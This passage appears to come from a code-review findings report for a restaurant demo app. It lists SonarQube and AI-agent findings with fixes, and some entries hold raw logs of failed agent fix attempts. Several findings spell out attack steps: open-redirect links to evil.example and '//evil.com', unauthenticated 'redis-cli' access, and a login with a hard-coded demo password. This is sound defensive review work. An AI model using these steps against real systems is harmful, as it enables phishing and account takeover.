- **Status:** The fix failed: Tirion exited with code 1: tirion: session sess_855d87924a2650f0 tool: read_slice, backend/src/seed/seed.ts tool: grep, (?i)seed\|demo1234\|password123\|process\.env\|DEMO_ tool: glob, backend/** tool: read_slice, backend/package.json tool: read_slice tool: grep, tiffin-demo\|npm (run\|start\|test\|ci)\|DB_PATH tool: glob, **/node_modules/.package-lock.json tool: apply_patch, backend/src/seed/seed.ts tool: shell, npm run typecheck --prefix backend tool: shell, npm test --prefix backend tool: shell, npm test --prefix backend, failed: exit 1 permission: shell, allowed once without asking tool: shell, $env:DB_PATH = Join-Path (\[IO.Path]::GetTempPath()) "seed-check-$PID.db"; npm run seed --prefix backend; $code = $LASTEXITCODE; Remove-Item "$env:DB_PATH*"; git status --short; exit $code tool: grep, import\|Math\.(round\|floor\|ceil)\|percent tool: shell, git diff --stat; git diff --check tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 1m 28s, 13 tool calls, 1 failed, 13 files, claude-opus-5-5, 218,254 input and 5,813 output tokens, $0.41, session sess_855d87924a2650f0 warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm test --prefix backend` still fails, continue it in the session with `tirion --resume sess_855d87924a2650f0`
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `backend/src/seed/seed.ts:7`
- **Found by:** SonarQube Cloud, rule `typescript:S2068`
- **Finding:** `cve-9675f4807e9e`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP7uEQoGrBCTx5x

```ts
      4 | import { photo, RESTAURANTS, REVIEWS } from './data.js';
      5 | 
      6 | /** Shared password for the demo accounts. The README points here. */
>     7 | export const DEMO_PASSWORD = 'tiffin-demo';
      8 | export const DEMO_CUSTOMER = 'customer@example.com';
      9 | export const ownerEmail = (index: number) => `owner${index + 1}@example.com`;
     10 | 
```

#### What's wrong

Review this potentially hard-coded password.

#### The rule it breaks

Credentials should not be hard-coded

#### Why it matters

Hard-coding credentials in source code or binaries makes it easy for attackers to extract sensitive information, especially in distributed or
open-source applications. This practice exposes your application to significant security risks.

This rule flags instances of hard-coded credentials used in database and LDAP connections. It looks for hard-coded credentials in connection
strings, and for variable names that match any of the patterns from the provided list.

In the past, it has led to the following vulnerabilities:

- CVE-2019-13466
- CVE-2018-15389

#### How to fix it

Credentials should be stored in a configuration file that is not committed to the code repository, in a database, or managed by your cloud
provider’s secrets management service. If a password is exposed in the source code, it must be changed immediately.

**Code Examples**

**Noncompliant code example**

```
const mysql = require('mysql');

const connection = mysql.createConnection({
  host:'localhost',
  user: "admin",
  database: "project",
  password: "mypassword", // Noncompliant
  multipleStatements: true
});

connection.connect();
```

**Compliant solution**

```
const mysql = require('mysql');

const connection = mysql.createConnection({
  host: process.env.MYSQL_URL,
  user: process.env.MYSQL_USERNAME,
  password: process.env.MYSQL_PASSWORD,
  database: process.env.MYSQL_DATABASE
});
connection.connect();
```

### 11. API listens on all network interfaces by default

- **Status:** The fix failed: Tirion exited with code 1: onfig.ts tool: grep, \bHOST\b\|0\.0\.0\.0\|127\.0\.0\.1\|config\.host\|localhost tool: glob, **/*{test,spec,Dockerfile,.env}* tool: read_slice, backend/package.json tool: read_slice, docker-compose.yml tool: read_slice, backend/src/server.ts tool: grep, \bHOST\b\|0\.0\.0\.0\|127\.0\.0\.1\|localhost\|loadConfig tool: read_slice, backend/test/pricing.test.ts tool: shell, Test-Path node_modules, backend/node_modules, node_modules/tsx tool: apply_patch, backend/src/config.ts tool: shell, npm test tool: shell, npm test, failed: exit 1 tool: shell, npm run typecheck tool: grep, config\.js\|Math\.(round\|ceil\|floor)\|discount tool: shell, git status --short; git diff HEAD --stat; 1..6 \| ForEach-Object { node --import tsx --test test/pricing.test.ts 2>&1 \| Select-String -Pattern '^. (pass\|fail) \d\|subtotal \d\|!==' \| ForEach-Object { $_.Line.Trim() }; '--' } tool: shell, node --import tsx --test test/config.test.ts tool: task_stop, 14 tool: task_stop, 13 tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 5m 13s, 17 tool calls, 3 incomplete, 7 files, claude-opus-5-5, 183,051 input and 4,533 output tokens, $0.25, session sess_116789e4005f7cc8 warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm test` still fails, continue it in the session with `tirion --resume sess_116789e4005f7cc8`
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `backend/src/config.ts:29`
- **Found by:** Tirion
- **Finding:** `code-bug-72bf1394378f`

```ts
     26 |   const backendRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
     27 |   return {
     28 |     dbPath: process.env.DB_PATH || path.join(backendRoot, 'data', 'app.db'),
>    29 |     host: process.env.HOST || '0.0.0.0',
     30 |     port: numberFromEnv('PORT', 4000),
     31 |     cookieSecure: process.env.COOKIE_SECURE === 'true',
     32 |     pickupDelayMs: numberFromEnv('PICKUP_DELAY_SECONDS', 30) * 1000,
```

#### What's wrong

When `HOST` is not set, the server binds to every network interface:

```ts
host: process.env.HOST || '0.0.0.0',
```

The README says to run this app only on localhost, and the frontend reaches the API at `http://127.0.0.1:4000`, so nothing needs the wider binding. On first start, `server.ts` also fills an empty database with customer and owner accounts that share one password published in the source code. The default therefore exposes accounts with known credentials.

#### When it happens

A developer runs `npm run dev` on a shared or public Wi-Fi network without setting `HOST`, and the machine's firewall allows the connection. Another device on the network opens `http://<developer-ip>:4000/api/auth/login` and signs in as `owner1@example.com` with the published demo password.

#### Why it matters

Other people on the network can reach the API directly. They can sign in as any demo owner or customer, change menus and orders, and read data of anyone who registered. Traffic to this port is also unencrypted HTTP.

#### How to fix it

Default to the loopback address and make wider access an explicit choice:

```ts
host: process.env.HOST || '127.0.0.1',
```

Update the default in the README's settings table as well.

### 12. Open redirect through `next` on the restaurant share link

- **Status:** Fixed in PR #21, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `backend/src/routes/restaurants.ts:97`
- **Found by:** Tirion
- **Finding:** `code-bug-ba108508e6fd`

```ts
     94 |     const row = getRestaurant(db, idParam(req, 'id', 'Restaurant'));
     95 |     if (!row) throw notFound('Restaurant');
     96 |     const next = req.query.next ? String(req.query.next) : `/restaurants/${row.id}`;
>    97 |     res.redirect(next);
     98 |   });
     99 | 
    100 |   router.get('/restaurants/:id', (req, res) => {
```

#### What's wrong

The share endpoint redirects to whatever address the caller supplies:

```ts
const next = req.query.next ? String(req.query.next) : `/restaurants/${row.id}`;
res.redirect(next);
```

The parameter is meant to name a page in this app, but nothing checks that it is a local path. Absolute URLs (`https://...`) and protocol-relative URLs (`//host`) are both accepted.

#### When it happens

An attacker sends out `http://<app>/api/restaurants/1/share?next=https://evil.example/login`. The link shows the app's real address, but the server answers with a 302 to the attacker's site, which can imitate the login page.

#### Why it matters

Users who trust the app's domain can be sent to phishing or malware pages. The endpoint needs no sign-in, so anyone can create such links.

#### How to fix it

Resolve the value against a fixed origin and accept it only if it stays there:

```ts
const fallback = `/restaurants/${row.id}`;
let target = fallback;
if (typeof req.query.next === 'string' && req.query.next.startsWith('/')) {
  try {
    const url = new URL(req.query.next, 'http://local.invalid');
    if (url.origin === 'http://local.invalid' && !url.pathname.startsWith('//')) {
      target = url.pathname + url.search + url.hash;
    }
  } catch {
    // keep the fallback
  }
}
res.redirect(target);
```

### 13. Redis is published on all network interfaces with no password

- **Status:** Fixed in PR #23, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `docker-compose.yml:5`
- **Found by:** Tirion
- **Finding:** `code-bug-b5d9d6799191`

```yml
      2 |   redis:
      3 |     image: redis:8-alpine
      4 |     ports:
>     5 |       - "6379:6379"
      6 |     restart: unless-stopped
      7 | 
```

#### What's wrong

The port mapping `"6379:6379"` has no host address, so Docker binds it to `0.0.0.0`, meaning every network interface of the machine.

The service also sets no password: there is no `command: redis-server --requirepass ...` and no ACL file. The official Redis image turns off Redis's protected mode, which would otherwise refuse remote clients when no password is set. Docker's published ports also often bypass host firewall tools such as `ufw`.

The README only needs Redis at `redis://localhost:6379`, so access from other machines is not required.

#### When it happens

A developer runs `docker compose up -d`, as the README suggests, on a shared network such as an office or café Wi-Fi, or on a cloud VM. Anyone who can reach the machine runs `redis-cli -h <ip>` and gets full access without logging in.

#### Why it matters

An attacker on the network can read, change or delete all cached data and run admin commands such as `CONFIG SET` and `FLUSHALL`. They can overwrite the `meta` key, which the API returns as is, to break or falsify the home page's cities, cuisines and coupons. They can also fill the machine's memory. Open Redis servers are a common target for automated attacks.

#### How to fix it

Publish the port on loopback only, and ideally set a password as well:

```yaml
services:
  redis:
    image: redis:8-alpine
    command: ["redis-server", "--requirepass", "${REDIS_PASSWORD:?set REDIS_PASSWORD}"]
    ports:
      - "127.0.0.1:6379:6379"
    restart: unless-stopped
```

If a password is set, include it in `REDIS_URL`.

### 14. Open redirect after sign-in: `destination()` can return a `//evil.com` path

- **Status:** Fixed in PR #25, waiting for the quality gate
- **Type:** Vulnerability
- **Severity:** MAJOR
- **Where:** `frontend/src/lib/session.tsx:42`
- **Found by:** Tirion
- **Finding:** `code-bug-31f8c8592dd3`

```tsx
     39 |     const url = new URL(next, window.location.origin);
     40 |     if (url.origin !== window.location.origin) return home;
     41 |     const ownerPage = url.pathname === '/owner' || url.pathname.startsWith('/owner/');
>    42 |     return ownerPage === (user.role === 'owner') ? url.pathname + url.search : home;
     43 |   } catch {
     44 |     return home;
     45 |   }
```

#### What's wrong

`destination()` decides where to send a user after signing in, using the `next` query parameter. Its comment promises that "Only same-site paths are followed".

1. It parses `next` with `new URL(next, window.location.origin)` and checks that the origin matches the site.
2. It then discards the checked URL and returns only `url.pathname + url.search`.
3. A same-origin URL can have a pathname that starts with two slashes. For example, `new URL('/.//evil.com', origin)` has the site's own origin, but its `pathname` is `//evil.com`, because the `.` segment is removed.
4. The returned string `//evil.com` is a protocol-relative URL. `AuthForm` passes it to `router.replace(...)`, which resolves it again against the current page. This time it means `https://evil.com/`.

The origin check is therefore made on a different URL from the one that is followed. I confirmed this from the code and URL parsing rules. Next.js is not installed in this checkout, so I did not run the redirect itself.

#### When it happens

An attacker sends a customer the link `https://<site>/login?next=/.//evil.com` (`/x/..//evil.com` also works). The customer signs in, or is already signed in. `destination()` returns `//evil.com`, and the router performs a full navigation to the attacker's site.

#### Why it matters

Any customer who follows a genuine-looking sign-in link can be sent to an attacker's site right after entering their password. That is well suited to phishing, such as a fake "wrong password, try again" page. Owner accounts are not affected by this form, because paths outside `/owner` send them to their home page.

#### How to fix it

Return a value that cannot be reinterpreted as another origin. Either reject paths starting with `//`, or return the full checked URL.

```ts
const path = url.pathname + url.search;
if (url.origin !== window.location.origin || url.pathname.startsWith('//')) return home;
return ownerPage === (user.role === 'owner') ? path : home;
```

### 15. Provide a compare function that depends on "String.localeCompare", to reliably sort elements alphabetically.

- **Status:** The fix failed: Tirion timed out: its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2429s for 1 background task to report (#11 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2399s for 1 background task to report (#11 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2369s for 1 background task to report (#11 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2339s for 1 background task to report (#11 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session tirion: waiting up to 2309s for 1 background task to report (#11 shell running — shell yielded its task handle after 120000 ms and is still running); press ctrl+c to stop waiting and finalize the session warning: --timeout elapsed; cancelling the run and finalizing the session tirion: cancelled after 30m 00s, 12 tool calls, 2 incomplete, 2 files, claude-haiku-5-5, 227,886 input and 2,707 output tokens, $0.08, session sess_5c30c00f3ac21c75 error: interrupted by termination signal (SIGTERM) next: continue it in the session with `tirion --resume sess_5c30c00f3ac21c75`
- **Type:** Bug
- **Severity:** CRITICAL
- **Where:** `backend/src/routes/restaurants.ts:38`
- **Found by:** SonarQube Cloud, rule `typescript:S2871`
- **Finding:** `cve-92525e7d02bf`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP_uEQoGrBCTx5z

```ts
     35 |     );
     36 |     const meta = {
     37 |       cities: CITIES,
>    38 |       cuisines: [...cuisines].sort(),
     39 |       coupons: COUPONS.map(({ code, description }) => ({ code, description })),
     40 |     };
     41 |     try {
```

#### What's wrong

Provide a compare function that depends on "String.localeCompare", to reliably sort elements alphabetically.

#### The rule it breaks

"Array.prototype.sort()" and "Array.prototype.toSorted()" should use a compare function

#### Why it matters

JavaScript provides built-in methods to sort arrays, making it convenient for developers to manipulate data. There are two primary ways to sort an
array:

- `Array.prototype.sort()`: This method sorts the elements of an array in place and returns the sorted array.
- `Array.prototype.toSorted()`: This method is designed to return a new sorted array, leaving the original array unchanged.

The default sort order is lexicographic (dictionary) order, based on the string representation of the elements. This means that when sorting an
array of strings, numbers, or other elements, they are converted to strings and sorted according to their Unicode code points (UTF-16). For most
cases, this default behavior is suitable when sorting an array of strings.

However, it’s essential to be aware of potential pitfalls when sorting arrays of non-string elements, particularly numbers. The lexicographic order
may not always produce the expected results for numbers:

```
const numbers = [10, 2, 30, 1, 5];
numbers.sort(); // Noncompliant: lexicographic sort
console.log(numbers); // Output: [1, 10, 2, 30, 5]
```

To sort numbers correctly, you must provide a custom comparison function that returns the correct ordering:

```
const numbers = [10, 2, 30, 1, 5];
numbers.sort((a, b) => a - b);
console.log(numbers); // Output: [1, 2, 5, 10, 30]
```

Even to sort strings, the default sort order may give unexpected results. Not only does it not support localization, it also doesn’t fully support
Unicode, as it only considers UTF-16 code units. For example, in the code below, `"eΔ"` is surprisingly before and after `"éΔ"`.
To guarantee that the sorting is reliable and remains as such in the long run, it is necessary to provide a compare function that is both locale and
Unicode aware - typically `String.localeCompare`.

```
const code1 = '\u00e9\u0394'; // "éΔ"
const code2 = '\u0065\u0301\u0394'; // "éΔ" using Unicode combining marks
const code3 = '\u0065\u0394'; // "eΔ"
console.log([code1, code2, code3].sort()); // Noncompliant: ["éΔ", "eΔ", "éΔ"], "eΔ" position is inconsistent
console.log([code1, code2, code3].sort((a, b) => a.localeCompare(b))); // ["eΔ", "éΔ", "éΔ"]
```

**Exceptions**

This rule does not apply when two arrays of primitive values are sorted with the same method and then serialized before an equality or inequality
comparison. In patterns such as `JSON.stringify(a.sort()) === JSON.stringify(b.sort())` or `JSON.stringify(a.toSorted()) !==
JSON.stringify(b.toSorted())`, sorting is only used to normalize element order before comparing the serialized values.

```
function haveSameElements(left, right) {
  return JSON.stringify(left.sort()) === JSON.stringify(right.sort());
}

function differ(left, right) {
  return JSON.stringify(left.toSorted()) !== JSON.stringify(right.toSorted());
}
```

### 16. Consider using 'await' for the promise inside this 'try' or replace it with 'Promise.prototype.catch(...)' usage.

- **Status:** Fixed in PR #7, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/routes/restaurants.ts:41`
- **Found by:** SonarQube Cloud, rule `typescript:S4822`
- **Finding:** `cve-2e38d9fc6a25`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP_uEQoGrBCTx50

```ts
     38 |       cuisines: [...cuisines].sort(),
     39 |       coupons: COUPONS.map(({ code, description }) => ({ code, description })),
     40 |     };
>    41 |     try {
     42 |       writeCache('meta', meta, META_CACHE_SECONDS);
     43 |     } catch (error) {
     44 |       console.error(error);
```

#### What's wrong

Consider using 'await' for the promise inside this 'try' or replace it with 'Promise.prototype.catch(...)' usage.

#### How it happens

- `backend/src/routes/restaurants.ts:42`: Promise

#### The rule it breaks

Promise rejections should not be caught by "try" blocks

#### Why it matters

An exception thrown inside a promise will not be caught by a nesting `try` block due to the asynchronous nature of execution.

Promises are designed to propagate errors to the next error handler or catch() block in the promise chain. Promises are asynchronous and operate
outside of the normal call stack. When a Promise is created, it is added to the microtask queue, which is processed after the current call stack has
completed. This means that the try-catch block surrounding the Promise will have already completed by the time the Promise is resolved or rejected.
Therefore, any error occurring within the Promise will not be caught by the try-catch block.

```
function foo() {
  try { // Noncompliant: Promise rejection will not be caught
    runPromiseThatRejects();
  } catch (e) {
    console.log("Failed to run promise", e);
  }
}
```

Instead of using a try-catch block to handle errors in a Promise chain, use the Promise.catch() method. This method allows you to specify a
callback function that will be executed if the Promise is rejected.

```
function foo() {
  runPromiseThatRejects().catch(e => console.log("Failed to run promise", e));
}
```

Alternatively, wait for the Promise fulfillment value using `await`. It is used to unwrap promises and pauses the execution of its
surrounding `async` function until the promise is settled (that is, fulfilled or rejected). Any errors that occur within the Promise will
be thrown as exceptions.

```
async function foo() {
  try {
    await runPromiseThatRejects();
  } catch (e) {
    console.log("Failed to run promise", e);
  }
}
```

This rule reports `try...catch` statements containing nothing else but call(s) to a function returning a `Promise` (thus,
it’s less likely that `catch` is intended to catch something else than `Promise` rejection).

### 17. Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator.

- **Status:** Fixed in PR #8, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/routes/restaurants.ts:42`
- **Found by:** SonarQube Cloud, rule `typescript:S9383`
- **Finding:** `cve-1f3c7d928fc5`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP_uEQoGrBCTx51

```ts
     39 |       coupons: COUPONS.map(({ code, description }) => ({ code, description })),
     40 |     };
     41 |     try {
>    42 |       writeCache('meta', meta, META_CACHE_SECONDS);
     43 |     } catch (error) {
     44 |       console.error(error);
     45 |     }
```

#### What's wrong

Promises must be awaited, end with a call to .catch, end with a call to .then with a rejection handler or be explicitly marked as ignored with the `void` operator.

#### The rule it breaks

Promises should not be left unhandled

#### How to fix it

Make sure every Promise-returning statement is handled in one of the following ways:

- `await` it.
- `return` it, so that the caller becomes responsible for handling it.
- Attach a rejection handler with `.catch()`, or pass a rejection handler as the second argument to `.then()`.
- If you are dealing with several Promises at once, combine them with `Promise.all()`, `Promise.allSettled()`,
`Promise.race()`, or `Promise.any()` before handling the result, instead of leaving an array of Promises unhandled.

If a Promise’s outcome genuinely does not matter and you want to make that explicit, use the `void` operator on the expression. This
documents that the Promise is intentionally left unobserved. Note that this does not make rejections disappear: it only silences this rule, so it
should be reserved for Promises that you know cannot practically reject, or that are otherwise covered by a global unhandled-rejection handler.

**Noncompliant code example**

```
function sendMetrics(payload) {
  fetch('/metrics', { method: 'POST', body: payload }); // Noncompliant: nothing handles a failed request
}
```

**Compliant solution**

```
async function sendMetrics(payload) {
  await fetch('/metrics', { method: 'POST', body: payload });
}
```

**Noncompliant code example**

```
function logAndForget() {
  fetchLogs().then(logs => storeLogs(logs)); // Noncompliant: no rejection handler
}
```

**Compliant solution**

```
function logAndForget() {
  fetchLogs()
    .then(logs => storeLogs(logs))
    .catch(error => reportError(error));
}
```

**Noncompliant code example**

```
function notifyAll(subscribers) {
  subscribers.map(subscriber => subscriber.notify()); // Noncompliant: an array of unhandled Promises
}
```

**Compliant solution**

```
async function notifyAll(subscribers) {
  await Promise.all(subscribers.map(subscriber => subscriber.notify()));
}
```

**Noncompliant code example**

```
function onClick() {
  trackEvent('button_clicked'); // Noncompliant: the Promise is left unhandled and is not marked as intentionally ignored
}
```

**Compliant solution**

```
function onClick() {
  // The analytics call is not expected to fail in a way that matters here.
  void trackEvent('button_clicked');
}
```

#### Why it matters

A Promise represents the eventual result of an asynchronous operation. When a Promise is created but neither awaited, returned, nor given a
rejection handler, it is said to be "floating": nothing in the code observes whether it eventually resolves or rejects.

This is a frequent source of bugs:

- If the Promise rejects, nothing in the code reacts to the failure. The rejection escapes to the runtime’s global handler instead of the error
handling around the call site, so recovery, retries, and user-facing messages never run.
- Operations that were meant to happen in a specific order may instead run concurrently or out of order, because the code moved on before the
asynchronous operation completed. Code that depends on the result may then execute too early, using stale or default data.
- An array of Promises, such as the result of a `map()` call, is just as easy to leave unhandled as a single Promise, and is a common
way to accidentally launch several operations without ever finding out if any of them failed.

This rule applies to Promise-valued statements. Promises used where another type is expected, such as in a conditional or a spread, are covered by
S6544.

**What is the potential impact?**

An unhandled rejection is not contained to the operation that failed. Since Node.js 15, the default `--unhandled-rejections` mode is `throw`, which
raises the rejection as an uncaught exception and terminates the process unless an `unhandledRejection` hook is registered. A single
unobserved background task can therefore take down a server that was otherwise healthy.

### 18. Remove this conditional structure or edit its code blocks so that they're not all the same.

- **Status:** Fixed in PR #9, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `backend/src/services/orders.ts:185`
- **Found by:** SonarQube Cloud, rule `typescript:S3923`
- **Finding:** `cve-eb927efc68ca`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RP9uEQoGrBCTx5y

```ts
    182 |         id, line.menuItemId, line.name, line.isVeg ? 1 : 0, line.price, line.quantity,
    183 |       );
    184 |     }
>   185 |     if (input.paymentMethod === 'cod') {
>   186 |       addEvent(db, id, 'placed', now);
>   187 |     } else {
>   188 |       addEvent(db, id, 'placed', now);
>   189 |     }
    190 |     return { id, created: true };
    191 |   });
    192 | }
```

#### What's wrong

Remove this conditional structure or edit its code blocks so that they're not all the same.

#### The rule it breaks

All branches in a conditional structure should not have exactly the same implementation

#### Why it matters

Having all branches of a `switch` or `if` chain with the same implementation indicates a problem.

In the following code:

```
if (b == 0) {  // Noncompliant
  doOneMoreThing();
}
else {
  doOneMoreThing();
}

let a = (b == 0) ? getValue() : getValue();   // Noncompliant

switch (i) {  // Noncompliant
  case 1:
    doSomething();
    break;
  case 2:
    doSomething();
    break;
  case 3:
    doSomething();
    break;
  default:
    doSomething();
}
```

Either there is a copy-paste error that needs fixing or an unnecessary `switch` or `if` chain that should be removed.

**Exceptions**

This rule does not apply to `if` chains without `else`, nor to `switch` without a `default` clause.

```
if(b == 0) {    //no issue, this could have been done on purpose to make the code more readable
  doSomething();
} else if(b == 1) {
  doSomething();
}
```

### 19. Add an explicit "type" attribute to this button.

- **Status:** Fixed in PR #11, waiting for the quality gate
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/checkout/page.tsx:214`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-ce07bc451e89`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQJuEQoGrBCTx59

```tsx
    211 |         <section aria-label="Order total" className="panel lg:sticky lg:top-24">
    212 |           <form onSubmit={applyCoupon} className="flex gap-2">
    213 |             <input key={coupon} name="coupon" aria-label="Coupon code" placeholder="Coupon code" maxLength={30} defaultValue={coupon} className="field min-w-0 uppercase placeholder:normal-case" />
>   214 |             <button className="btn">Apply</button>
    215 |           </form>
    216 |           {coupon && (
    217 |             <button className="link mt-2 text-sm" onClick={() => setCoupon('')}>
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 20. Add an explicit "type" attribute to this button.

- **Status:** The fix failed: Tirion exited with code 1: w-network` or `\[permissions] unattended_network_consent` for any command, or, for a command that names its host, `--allow-network=\<host>`, an `allow = \["Net(\<host>)"]` rule or the shell sandbox `egress_allowed_host_patterns` setting; the permission was applied tool: shell, npm ci --prefix frontend --ignore-scripts --no-audit --no-fund tool: shell, npm ci --prefix frontend --ignore-scripts --no-audit --no-fund, denied: the up-front headless network posture did not permit this request; this command names no host, so only a bare `--allow-network` or `\[permissions] unattended_network_consent = "allow"` stated before the run covers it, if this egress is intended; capability=network target=npm ci --prefix frontend --ignore-scripts --no-audit --no-fund risk=high tool: shell, npm run typecheck --prefix frontend tool: shell, npm run typecheck --prefix frontend, failed: exit 1 tool: shell, git status --short; git diff tirion: Waiting for the memory pass to end; ctrl+c stops waiting and closes the session tirion: incomplete after 1m 17s, 15 tool calls, 8 incomplete, 2 files, claude-opus-5-5, 316,017 input and 3,836 output tokens, $0.34, session sess_5c56b07e2f397989 warning: stopped early because the model did not produce a usable result after retrying. Completion recovery stopped: the check still fails after one request, with no file changed since. The check `shell: npm run typecheck --prefix frontend` still fails, continue it in the session with `tirion --resume sess_5c56b07e2f397989`
- **Type:** Bug
- **Severity:** MAJOR
- **Where:** `frontend/src/app/orders/[id]/page.tsx:186`
- **Found by:** SonarQube Cloud, rule `typescript:S9011`
- **Finding:** `cve-5b5d8080b67e`
- **Link:** https://sonarcloud.io/project/issues?id=Adithya-Sr_restaurant-demo&issues=AaKO6RQHuEQoGrBCTx56

```tsx
    183 |           <textarea className="field mt-1 font-normal" rows={3} maxLength={500} value={comment} onChange={(event) => setComment(event.target.value)} />
    184 |         </label>
    185 |         <FormError error={error} />
>   186 |         <button className="btn btn-primary justify-self-start" disabled={busy || !rating}>
>   187 |           Post review
>   188 |         </button>
    189 |       </form>
    190 |     </section>
    191 |   );
```

#### What's wrong

Add an explicit "type" attribute to this button.

#### The rule it breaks

"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```

### 21. Add an explicit "type" attribute to this button.

